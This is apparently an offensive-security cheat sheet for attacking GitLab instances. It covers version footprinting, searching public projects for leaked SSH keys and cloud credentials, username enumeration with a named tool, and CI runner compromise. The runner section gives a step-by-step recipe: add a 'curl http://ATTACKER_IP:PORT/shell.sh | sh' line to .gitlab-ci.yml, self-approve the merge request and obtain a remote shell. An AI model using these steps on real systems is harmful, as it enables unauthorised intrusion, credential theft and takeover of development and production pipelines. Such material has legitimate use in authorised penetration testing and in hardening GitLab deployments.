# Gitlab

## Discovery and Enumeration

Gitlab version footprinting

Browse to /help page of the target URL:

```
https://gitlab.victim.com/help
```

Exploring the platform

Browse to /explore to see for interesting loot in public projects like SSH Keys, Cloud credentials, API Keys, etc.

```
https://gitlab.victim.com/explore
```

Other interesting tabs and functions:

```
groups, snippets, help, search function
```

Try to sign-up an new account in case the victim did not set up allowlisting for company accounts only.

## Username Enumeration

Tool: https://github.com/dpgg101/GitLabUserEnum

### 1) Enumerate valid users in a Gitlab instance

```
python3 gitlab_userenum.py --url https://gitlab.victim.com/ --userlist users.txt
```


## Gitlab runner compromise

#### TIP: Depending on the context the runner is running, you may even compromise DEV and PROD environments respectively.

## MISCONFIGURED ACCESS GATES

EXAMPLE:

#### 1) Update the .gitlab-ci.yml file with 
```
    "curl http://ATTACKER_IP:PORT/shell.sh | sh" 
```    
#### on the script paragraph.

#### 2) Commit changes

#### 3) Create merge request

#### 4) Approval is OPTIONAL (Obviously this is a logic flaw of Gitlab) so we can approve our own merge requests without restrictions

#### 5) Enjoy your shell
